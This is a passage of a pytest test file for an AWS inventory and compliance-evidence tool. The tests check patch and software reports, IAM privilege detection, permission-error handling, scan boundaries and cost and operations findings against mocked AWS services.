    assert "2 of 4 running instances inventoried" in summary_text
    meta = {r[0].value: r[1].value for r in inv["Summary"].iter_rows(max_row=10) if r[0].value}
    assert meta["Total resources"] == 4  # instances only - packages are not counted as resources
    assert (inv_csv / "Software Summary.csv").exists() and not (inv_csv / "Patch Compliance.csv").exists()

    sec = load_workbook(sec_x)
    assert "Patch Compliance" in sec.sheetnames

    iiw = load_workbook(iiw_x)["Inventory"]
    hdr = [c.value for c in iiw[1]]
    pl = {r[0].value: r[hdr.index("Patch Level")].value for r in iiw.iter_rows(min_row=2)}
    assert pl["i-aaa"].startswith("Compliant: 0 missing") and "5 missing" in pl["i-bbb"]

    findings, _ = run_checks(res)
    si2 = {(f.resource, f.severity, f.issue) for f in findings if f.control == "SI-2"}
    assert ("i-bbb", "High", "5 missing patches (3 critical/security)") in si2
    assert any(r == "i-ccc" and "Never scanned" in i for r, _, i in si2)
    assert any(r == "i-ddd" and "Not managed" in i for r, _, i in si2)
    assert not any(r == "i-aaa" for r, _, _ in si2)


def test_instance_links_to_its_software(tmp_path):
    import datetime as dt
    from cloudcensus.output import write_all
    from cloudcensus.registry import select as sel
    from cloudcensus.runner import ScanResult
    sw, pc = _software_and_patch_rows()
    ec2 = [{"Account": "123456789012", "Region": REGION, "InstanceId": i, "Name": n, "State": "running"}
           for i, n in (("i-aaa", "web1"), ("i-bbb", "db1"), ("i-ccc", "app1"))]
    res = ScanResult("123456789012", "aws", "arn:aws:iam::123456789012:user/jdoe", [REGION],
                     started=dt.datetime.now(dt.timezone.utc), finished=dt.datetime.now(dt.timezone.utc),
                     rows={"ec2_instances": ec2, "software_inventory": sw},
                     collectors=sel(["ec2_instances", "software_inventory"]))
    wb = load_workbook(write_all(res, tmp_path, ["xlsx"], "TestSystem")[0])
    ec2_ws, sw_ws = wb["EC2 Instances"], wb["Software Inventory"]
    hdr = [c.value for c in ec2_ws[1]]
    sw_hdr = [c.value for c in sw_ws[1]]
    for r in range(2, ec2_ws.max_row + 1):
        iid = ec2_ws.cell(row=r, column=hdr.index("InstanceId") + 1).value
        cell = ec2_ws.cell(row=r, column=hdr.index("InstalledSoftware") + 1)
        if iid == "i-ccc":                      # no software -> no link
            assert cell.hyperlink is None
            continue
        target = int(cell.hyperlink.location.split("!A")[1])
        assert sw_ws.cell(row=target, column=sw_hdr.index("InstanceId") + 1).value == iid
        # the block is contiguous and the first row links back to the instance
        block = [sw_ws.cell(row=x, column=sw_hdr.index("InstanceId") + 1).value
                 for x in range(target, target + int(cell.value.split()[0]))]
        assert set(block) == {iid}
        back = sw_ws.cell(row=target, column=sw_hdr.index("InstanceId") + 1).hyperlink.location
        assert back == f"'EC2 Instances'!A{r}"


def test_patch_details_and_links(tmp_path):
    import datetime as dt
    from cloudcensus.collectors.software import patch_details
    from cloudcensus.evidence import write_evidence
    from cloudcensus.registry import select as sel
    from cloudcensus.runner import ScanResult
    t0 = dt.datetime(2026, 12, 1, tzinfo=dt.timezone.utc)
    pt = lambda title, state, kb="KB1", cls="SecurityUpdates", sev="Important", cve="": {
        "Title": title, "KBId": kb, "Classification": cls, "Severity": sev, "State": state,
        "InstalledTime": t0, "CVEIds": cve}
    ctx = _stubbed_ctx({
        "ssm": [("describe_instance_information", {"InstanceInformationList": [
                    {"InstanceId": "i-aaa"}, {"InstanceId": "i-bbb"}]}),
                ("describe_instance_patches", {"Patches": [
                    pt("openssl-3.0.7-25", "INSTALLED"), pt("kernel-5.14.0-427", "NOT_APPLICABLE"),
                    pt("curl-8.5.0-2", "MISSING", cve="CVE-2026-0001,CVE-2026-0002")]}),
                ("describe_instance_patches", {"Patches": [pt("KB5034439", "FAILED", kb="KB5034439")]})],
        "ec2": [EC2_NAMES]})
    rows = [{"Account": "123456789012", "Region": REGION, **r} for r in patch_details(ctx)]
    aaa = [r for r in rows if r["InstanceId"] == "i-aaa"]
    assert [r["State"] for r in aaa] == ["Missing", "Installed"]       # needs-attention first; N/A dropped
    assert aaa[0]["CVEs"].startswith("CVE-2026-0001") and aaa[0]["InstanceName"] == "web1"

    compliance = [{"Account": "123456789012", "Region": REGION, "InstanceId": i, "InstanceName": n,
                   "PatchStatus": s} for i, n, s in (("i-aaa", "web1", "Non-compliant"),
                                                      ("i-bbb", "db1", "Non-compliant"),
                                                      ("i-ccc", "app1", "Never scanned by Patch Manager"))]
    res = ScanResult("123456789012", "aws", "arn:aws:iam::123456789012:user/jdoe", [REGION],
                     started=dt.datetime.now(dt.timezone.utc), finished=dt.datetime.now(dt.timezone.utc),
                     rows={"patch_compliance": compliance, "patch_details": rows},
                     collectors=sel(["patch_compliance", "patch_details"]))
    wb = load_workbook(write_evidence(res, tmp_path / "sec.xlsx", "TestSystem"))
    pc, pd = wb["Patch Compliance"], wb["Patch Details"]
    hdr, dhdr = [c.value for c in pc[1]], [c.value for c in pd[1]]
    for r in range(2, pc.max_row + 1):
        iid = pc.cell(row=r, column=hdr.index("InstanceId") + 1).value
        cell = pc.cell(row=r, column=hdr.index("PatchDetails") + 1)
        if iid == "i-ccc":
            assert cell.hyperlink is None and not cell.value
            continue
        target = int(cell.hyperlink.location.split("!A")[1])
        n = int(cell.value.split()[0])
        block = {pd.cell(row=x, column=dhdr.index("InstanceId") + 1).value for x in range(target, target + n)}
        assert block == {iid}
        assert pd.cell(row=target, column=dhdr.index("InstanceId") + 1).hyperlink.location == f"'Patch Compliance'!A{r}"


def test_paginate_follows_nexttoken_without_sdk_paginator():
    from cloudcensus.util import paginate

    class C:
        calls = []

        def can_paginate(self, op):
            return False

        def list_things(self, **kw):
            self.calls.append(kw.get("NextToken"))
            pages = {None: ({"Items": [1, 2], "NextToken": "a"}), "a": {"Items": [3], "NextToken": "b"},
                     "b": {"Items": [4]}}
            return pages[kw.get("NextToken")]

    c = C()
    assert list(paginate(c, "list_things", "Items", Foo=1)) == [1, 2, 3, 4]
    assert c.calls == [None, "a", "b"]


def test_software_and_patch_sheets_grouped_by_instance(tmp_path):
    import datetime as dt
    from cloudcensus.output import write_all
    from cloudcensus.registry import select as sel
    from cloudcensus.runner import ScanResult
    sw, pc = _software_and_patch_rows()
    ec2 = [{"Account": "123456789012", "Region": REGION, "InstanceId": i, "Name": n, "State": "running"}
           for i, n in (("i-aaa", "web1"), ("i-bbb", "db1"))]
    res = ScanResult("123456789012", "aws", "arn:aws:iam::123456789012:user/jdoe", [REGION],
                     started=dt.datetime.now(dt.timezone.utc), finished=dt.datetime.now(dt.timezone.utc),
                     rows={"ec2_instances": ec2, "software_inventory": sw},
                     collectors=sel(["ec2_instances", "software_inventory"]))
    wb = load_workbook(write_all(res, tmp_path, ["xlsx"], "Example")[0])
    names = wb.sheetnames
    assert names.index("Software Inventory") == names.index("EC2 Instances") + 1
    ws = wb["Software Inventory"]
    assert ws.sheet_properties.outlinePr.summaryBelow is False
    hdr = [c.value for c in ws[1]]
    sw_col, id_col = hdr.index("Software") + 1, hdr.index("InstanceId") + 1
    headers = {}
    for r in range(2, ws.max_row + 1):
        v = ws.cell(row=r, column=sw_col).value
        if ws.cell(row=r, column=sw_col).font.bold:
            headers[ws.cell(row=r, column=id_col).value] = (r, v)
            assert ws.row_dimensions[r].outlineLevel in (0, None) and ws.row_dimensions[r].collapsed
        else:
            assert ws.row_dimensions[r].outlineLevel == 1 and ws.row_dimensions[r].hidden
    # db1 sorts before web1; each header names the instance and its package count
    assert headers["i-bbb"][1] == "db1 (i-bbb) - 2 packages"
    assert headers["i-aaa"][1] == "web1 (i-aaa) - 2 packages"
    assert headers["i-bbb"][0] < headers["i-aaa"][0]
    # the EC2 link lands on the instance's header row, which stays visible when collapsed
    e = wb["EC2 Instances"]
    eh = [c.value for c in e[1]]
    for r in range(2, e.max_row + 1):
        iid = e.cell(row=r, column=eh.index("InstanceId") + 1).value
        loc = e.cell(row=r, column=eh.index("InstalledSoftware") + 1).hyperlink.location
        assert loc == f"'Software Inventory'!A{headers[iid][0]}"


def _deny(monkeypatch, *operations):
    """Make the given API operations fail with AccessDenied (on top of moto)."""
    from botocore.client import BaseClient
    from botocore.exceptions import ClientError
    current = BaseClient._make_api_call

    def call(self, operation, params):
        if operation in operations:
            raise ClientError({"Error": {"Code": "AccessDenied", "Message": f"denied {operation}"}}, operation)
        return current(self, operation, params)
    monkeypatch.setattr(BaseClient, "_make_api_call", call)


@mock_aws
def test_kms_key_kept_and_recorded_when_describe_denied(monkeypatch):
    boto3.client("kms", region_name=REGION).create_key(Description="app key")
    _deny(monkeypatch, "DescribeKey")
    res = run_scan(AwsContext(), select(["kms_keys"]), [REGION], quiet=True)
    assert len(res.rows["kms_keys"]) == 1 and res.rows["kms_keys"][0]["KeyManager"] == "unknown"
    assert any(e["Severity"] == "partial" and e["Code"] == "AccessDenied" for e in res.errors)


@mock_aws
def test_classic_elb_failure_keeps_v2_rows(monkeypatch):
    ec2 = boto3.client("ec2", region_name=REGION)
    vpc = ec2.create_vpc(CidrBlock="10.0.0.0/16")["Vpc"]["VpcId"]
    subs = [ec2.create_subnet(VpcId=vpc, CidrBlock=f"10.0.{i}.0/24", AvailabilityZone=f"{REGION}{z}")["Subnet"]["SubnetId"]
            for i, z in ((1, "a"), (2, "b"))]
    elbv2 = boto3.client("elbv2", region_name=REGION)
    lb = elbv2.create_load_balancer(Name="web", Subnets=subs, Scheme="internet-facing")["LoadBalancers"][0]
    elbv2.create_listener(LoadBalancerArn=lb["LoadBalancerArn"], Protocol="HTTP", Port=80, DefaultActions=[
        {"Type": "redirect", "RedirectConfig": {"Protocol": "HTTPS", "Port": "443", "StatusCode": "HTTP_301"}}])
    elbv2.create_listener(LoadBalancerArn=lb["LoadBalancerArn"], Protocol="HTTP", Port=8080, DefaultActions=[
        {"Type": "fixed-response", "FixedResponseConfig": {"StatusCode": "200"}}])
    from cloudcensus.collectors.network import load_balancers
    from cloudcensus.session import RegionContext
    aws = AwsContext()
    # classic ELB denied: v2 rows survive, the failure is recorded
    from botocore.client import BaseClient
    from botocore.exceptions import ClientError
    current = BaseClient._make_api_call

    def call(self, operation, params):
        if operation == "DescribeLoadBalancers" and self.meta.service_model.api_version == "2012-06-01":  # classic
            raise ClientError({"Error": {"Code": "AccessDenied", "Message": "denied"}}, operation)
        return current(self, operation, params)
    monkeypatch.setattr(BaseClient, "_make_api_call", call)
    ctx = RegionContext(aws, REGION)
    rows = load_balancers(ctx)
    assert [r["Name"] for r in rows] == ["web"]
    assert rows[0]["HTTPWithoutRedirect"] == "8080"          # port 80 redirects to HTTPS -> not flagged
    assert ctx.problems and "Classic ELB" in ctx.problems[0]["Message"]


@mock_aws
def test_denied_cloudtrail_is_incomplete_not_a_finding(monkeypatch, tmp_path):
    from cloudcensus.evidence import run_checks, write_evidence
    boto3.client("iam").create_user(UserName="ops")
    _deny(monkeypatch, "DescribeTrails")
    res = run_scan(AwsContext(), select(["cloudtrail_trails", "iam_users"]), [REGION], quiet=True)
    findings, _ = run_checks(res)
    assert not any(f.control == "AU-2" for f in findings)       # no false High from a permissions error
    wb = load_workbook(write_evidence(res, tmp_path / "e.xlsx"))
    st = {r[0].value: r[2].value for r in wb["Control Summary"].iter_rows(min_row=5) if r[0].value}
    assert st["AU-2"].startswith("Incomplete") and st["CM-8"].startswith("Incomplete")
    assert "Partial" in wb["Control Summary"]["A3"].value


@mock_aws
def test_exit_codes(monkeypatch, tmp_path):
    assert main(["scan", "-r", REGION, "-s", "vpcs", "-o", str(tmp_path / "a"), "-q"]) == 0
    _deny(monkeypatch, "DescribeFlowLogs")
    assert main(["scan", "-r", REGION, "-s", "vpcs", "-o", str(tmp_path / "b"), "-q"]) == 4   # nothing collected
    assert main(["scan", "-r", REGION, "-s", "vpcs,subnets", "-o", str(tmp_path / "c"), "-q"]) == 3  # partial


@mock_aws
def test_scan_timeout_reports_unfinished_tasks():
    import time as _t
    from cloudcensus.registry import Collector
    slow = Collector("slow", "Slow", "core", "ec2", lambda ctx: _t.sleep(3) or [])
    res = run_scan(AwsContext(), [slow], [REGION], quiet=True, timeout_minutes=1 / 60)
    assert any(e["Code"] == "Timeout" and e["Severity"] == "error" for e in res.errors)


def test_support_status_from_dated_table(tmp_path, monkeypatch):
    import datetime as dt
    from cloudcensus.osinfo import load_support_table, support_status
    day = dt.date(2026, 12, 14)
    assert support_status("Amazon Linux 2", day) == "End of support (2026-06-30)"
    assert support_status("Windows Server 2016", day) == "Support ends 2027-01-12"
    assert support_status("RHEL 7", day).startswith("End of maintenance (ELS available until 2028-06-30)")
    assert support_status("RHEL 9", day) == ""                     # not listed -> no flag
    assert all(r["source"].startswith("https://") and r["checked"] for r in load_support_table())
    own = tmp_path / "eos.csv"
    own.write_text("os,support_ends,meaning,source,checked\nRHEL 9,2026-01-01,End of test,https://x,2026-12-14\n")
    assert support_status("RHEL 9", day, load_support_table(str(own))) == "End of test (2026-01-01)"


def _res(rows):
    from datetime import datetime, timezone
    from cloudcensus.runner import ScanResult
    return ScanResult(account="123456789012", partition="aws", arn="arn:aws:iam::123456789012:user/jdoe",
                      regions=[REGION], started=datetime.now(timezone.utc), rows=rows)


def test_privileged_users_detected_and_mapped_to_ia2_1():
    from cloudcensus.collectors.iam import _privilege
    from cloudcensus.evidence import run_checks
    admin_doc = {"Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]}
    details = {
        "Policies": [{"Arn": "arn:aws:iam::1:policy/Custom", "PolicyVersionList": [
            {"IsDefaultVersion": True, "Document": {"Statement": [{"Effect": "Allow", "NotAction": "iam:*", "Resource": "*"}]}}]}],
        "GroupDetailList": [{"GroupName": "ops", "AttachedManagedPolicies": [
            {"PolicyName": "AdministratorAccess", "PolicyArn": "arn:aws:iam::aws:policy/AdministratorAccess"}]}],
        "UserDetailList": [
            {"UserName": "viaGroup", "GroupList": ["ops"]},
            {"UserName": "inline", "UserPolicyList": [{"PolicyName": "god", "PolicyDocument": admin_doc}]},
            {"UserName": "custom", "AttachedManagedPolicies": [{"PolicyName": "Custom", "PolicyArn": "arn:aws:iam::1:policy/Custom"}]},
            {"UserName": "reader", "AttachedManagedPolicies": [
                {"PolicyName": "ReadOnlyAccess", "PolicyArn": "arn:aws:iam::aws:policy/ReadOnlyAccess"}]},
        ]}
    p = _privilege(details)
    assert p["viaGroup"] == "AdministratorAccess via group ops"
    assert p["inline"] == "god (inline)" and p["custom"] == "Custom" and p["reader"] == ""
    users = [{"UserName": "admin", "Privileged": True, "PrivilegedVia": "AdministratorAccess",
              "ConsoleAccess": True, "MFAEnabled": False},
             {"UserName": "dev", "Privileged": False, "ConsoleAccess": True, "MFAEnabled": False}]
    findings, checked = run_checks(_res({"iam_users": users}))
    by_ctl = {f.control: f.resource for f in findings if f.resource in ("admin", "dev")}
    assert by_ctl == {"IA-2(1)": "admin", "IA-2(2)": "dev"}


def test_iiw_public_flags():
    from cloudcensus.iiw import build_rows
    rows = build_rows(_res({
        "lambda_functions": [{"FunctionName": "open", "Region": REGION, "FunctionUrlAuth": "NONE"},
                             {"FunctionName": "iam", "Region": REGION, "FunctionUrlAuth": "AWS_IAM"}],
        "rds_instances": [{"DBInstanceIdentifier": "m1", "Region": REGION, "ClusterIdentifier": "c1",
                           "PubliclyAccessible": True}],
        "rds_clusters": [{"DBClusterIdentifier": "c1", "Region": REGION},
                         {"DBClusterIdentifier": "c2", "Region": REGION}],
        "s3_buckets": [{"Bucket": "acl", "AclPublic": True, "PolicyIsPublic": False},
                       {"Bucket": "private", "AclPublic": False, "PolicyIsPublic": False}],
    }))
    pub = {r["Asset Type"] + ":" + str(r["UNIQUE ASSET IDENTIFIER"]).split(":")[-1]: r["Public"] for r in rows}
    assert pub["AWS Lambda Function:open"] == "Yes" and pub["AWS Lambda Function:iam"] == "No"
    assert [v for k, v in pub.items() if k.endswith(":c1")] == ["Yes"]
    assert [v for k, v in pub.items() if k.endswith(":c2")] == ["No"]
    assert pub["AWS S3 Bucket:acl"] == "Yes" and pub["AWS S3 Bucket:private"] == "No"


def test_multi_region_trail_deduped_to_home_region():
    from cloudcensus.registry import Collector
    from cloudcensus.runner import run_scan as rs

    def trails(ctx):
        return [{"TrailARN": "arn:t/org", "HomeRegion": "us-west-2", "Name": "org"}]
    col = Collector("cloudtrail_trails", "CloudTrail", "security", "cloudtrail", trails, dedupe="TrailARN")

    class Aws:
        account, partition, arn, fips, home_region = "1", "aws", "arn:aws:iam::1:user/x", False, "us-east-1"
        def service_regions(self, service): return []
        def client(self, *a, **k): return None
    res = rs(Aws(), [col], ["us-east-1", "us-west-2", "us-east-2"], quiet=True)
    assert [r["Region"] for r in res.rows["cloudtrail_trails"]] == ["us-west-2"]


@mock_aws
def test_boundary_file_scopes_scan_and_refuses_other_accounts(tmp_path, capsys):
    from cloudcensus.cli import read_boundary
    b = tmp_path / "boundary.txt"
    b.write_text("# system X boundary\naccount: 999999999999\nus-east-1   # primary\n")
    assert read_boundary(b) == (["us-east-1"], ["999999999999"])
    assert main(["scan", "--boundary", str(b), "-s", "vpcs", "-o", str(tmp_path), "-q"]) == 2
    assert "not in the boundary file" in capsys.readouterr().err
    b.write_text("123456789012\nus-east-1\n")              # moto's account
    assert main(["scan", "--boundary", str(b), "-r", "us-west-2", "-s", "vpcs", "-o", str(tmp_path), "-q"]) == 2
    assert "outside the boundary" in capsys.readouterr().err
    assert main(["scan", "--boundary", str(b), "-s", "vpcs", "-o", str(tmp_path), "-q", "--no-zip"]) == 0
    xlsx = capsys.readouterr().out.strip().splitlines()[0]
    meta = {r[0]: r[1] for r in load_workbook(xlsx)["Summary"].iter_rows(values_only=True) if r and r[0]}
    assert meta["Scope"] == "Authorization boundary file boundary.txt (1 region)"
    assert meta["API endpoints"] == "Standard (non-FIPS)"


def test_fips_setting(monkeypatch):
    from cloudcensus.cli import fips_setting
    monkeypatch.delenv("CLOUDCENSUS_FIPS", raising=False)
    assert fips_setting(None) is None and fips_setting(False) is False
    monkeypatch.setenv("CLOUDCENSUS_FIPS", "on")
    assert fips_setting(None) is True and fips_setting(False) is False   # flag wins
    monkeypatch.setenv("CLOUDCENSUS_FIPS", "off")
    assert fips_setting(None) is False
    monkeypatch.setenv("CLOUDCENSUS_FIPS", "maybe")
    with pytest.raises(ValueError):
        fips_setting(None)


@mock_aws
def test_ops_collectors_and_operations_checks(tmp_path):
    from cloudcensus.opschecks import run_ops_checks
    ec2 = boto3.client("ec2", region_name=REGION)
    ec2.create_volume(AvailabilityZone=f"{REGION}a", Size=20, VolumeType="gp2")      # unattached + gp2
    ec2.allocate_address(Domain="vpc")                                                # idle EIP
    vpc = ec2.create_vpc(CidrBlock="10.9.0.0/16")["Vpc"]["VpcId"]
    sub = ec2.create_subnet(VpcId=vpc, CidrBlock="10.9.1.0/24")["Subnet"]["SubnetId"]
    eip = ec2.allocate_address(Domain="vpc")["AllocationId"]
    ec2.create_nat_gateway(SubnetId=sub, AllocationId=eip)
    boto3.client("dynamodb", region_name=REGION).create_table(
        TableName="orders", KeySchema=[{"AttributeName": "id", "KeyType": "HASH"}],
        AttributeDefinitions=[{"AttributeName": "id", "AttributeType": "S"}], BillingMode="PAY_PER_REQUEST")
    boto3.client("sqs", region_name=REGION).create_queue(QueueName="jobs")
    boto3.client("secretsmanager", region_name=REGION).create_secret(Name="db/app", SecretString="never-read")
    boto3.client("ecr", region_name=REGION).create_repository(repositoryName="web")
    boto3.client("sns", region_name=REGION).create_topic(Name="alerts")
    boto3.client("ecs", region_name=REGION).create_cluster(clusterName="apps")
    boto3.client("efs", region_name=REGION).create_file_system(CreationToken="share")
    cw = boto3.client("cloudwatch", region_name=REGION)
    cw.put_metric_alarm(AlarmName="cpu-high", MetricName="CPUUtilization", Namespace="AWS/EC2", Statistic="Average",
                        Period=300, EvaluationPeriods=1, Threshold=90, ComparisonOperator="GreaterThanThreshold")
    cw.set_alarm_state(AlarmName="cpu-high", StateValue="ALARM", StateReason="test")

    res = run_scan(AwsContext(), select(["ops", "ebs_volumes", "ec2_instances"]), [REGION], quiet=True)
    assert not [e for e in res.errors if e["Severity"] != "info"]
    R = res.rows
    assert len(R["nat_gateways"]) == 1 and len(R["elastic_ips"]) == 2 and R["ecs_clusters"][0]["ClusterName"] == "apps"
    assert R["dynamodb_tables"][0]["PointInTimeRecovery"] is False and R["dynamodb_tables"][0]["_arn"]
    assert R["secrets"][0]["Name"] == "db/app" and "never-read" not in str(R["secrets"])   # metadata only
    assert R["efs_filesystems"][0]["_arn"] and R["sns_topics"][0]["TopicName"] == "alerts"

    findings, checks = run_ops_checks(res)
    got = {(f.check, f.resource_type) for f in findings}
    for expected in [("Unattached EBS volume", "EBS Volume"), ("gp2 volume (gp3 is cheaper)", "EBS Volume"),
                     ("Elastic IP not attached", "Elastic IP"), ("DynamoDB point-in-time recovery off", "DynamoDB Table"),
                     ("Resource not protected by AWS Backup", "DynamoDB Table"),
                     ("Resource not protected by AWS Backup", "EFS File System"),
                     ("CloudWatch alarm in ALARM state", "CloudWatch Alarm"),
                     ("CloudWatch alarm with no actions", "CloudWatch Alarm"), ("Secret not rotated", "Secret"),
                     ("ECR repository without scan on push", "ECR Repository"),
                     ("SQS queue without a dead-letter queue", "SQS Queue")]:
        assert expected in got, expected
    # one EIP is used by the NAT gateway, the other is idle
    assert sum(f.check == "Elastic IP not attached" for f in findings) == 1
    # checks with no source collector in this scan are not listed at all
    assert not any(c.check.startswith("RDS") for c in checks)

    from cloudcensus.output import write_all
    xlsx = write_all(res, tmp_path, ["xlsx", "csv", "json"], "Ops")
    wb = load_workbook(xlsx[0])
    assert wb.sheetnames[:2] == ["Summary", "Operations Checks"]
    sev = [r[0] for r in wb["Operations Checks"].iter_rows(min_row=5, values_only=True) if r[0] in ("High", "Medium", "Low")]
    assert sev == sorted(sev, key={"High": 0, "Medium": 1, "Low": 2}.get)
    assert (xlsx[1] / "Operations Checks.csv").exists()
    assert json.loads(xlsx[2].read_text())["operations_checks"]["findings"]


def test_ops_checks_partial_data_and_patching():
    from cloudcensus.opschecks import check_rows, run_ops_checks
    from cloudcensus.registry import load_all
    cols = load_all()
    res = _res({
        "ec2_instances": [
            {"InstanceId": "i-1", "Region": REGION, "State": "running", "InstanceType": "m4.large",
             "OS": "RHEL 7", "OSSupport": "End of maintenance (2024-06-30)", "SSMAgent": "Not managed"},
            {"InstanceId": "i-2", "Region": REGION, "State": "stopped", "InstanceType": "t3.small",
             "StoppedSince": "2025-01-01", "SSMAgent": "Online"}],
        "patch_compliance": [{"InstanceId": "i-1", "Region": REGION, "MissingCount": 3, "FailedCount": 0,
                              "CriticalNonCompliant": 1, "InstalledPendingReboot": 2}],
        "backup_protected_resources": [],
    })
    res.collectors = [cols["ec2_instances"], cols["patch_compliance"], cols["backup_protected_resources"]]
    res.errors = [{"Collector": "backup_protected_resources", "Region": REGION, "Severity": "error",
                   "Code": "AccessDenied", "Message": "denied"}]
    findings, checks = run_ops_checks(res)
    got = {(f.check, f.severity) for f in findings}
    assert ("Operating system past or near end of support", "High") in got
    assert ("Running instance not managed by Systems Manager", "Medium") in got
    assert ("Instance missing patches or with failed patches", "High") in got
    assert ("Instance pending reboot after patching", "Medium") in got
    assert ("Previous-generation instance type", "Low") in got
    assert ("Instance stopped more than 30 days", "Low") in got
    # Backup list unreadable: no false "not protected" findings, and the check says so
    assert not any(f.check == "Resource not protected by AWS Backup" for f in findings)
    status = {r["Check"]: r["Status"] for r in check_rows(checks)}
    assert status["Resource not protected by AWS Backup"].startswith("Partly checked - source data incomplete")
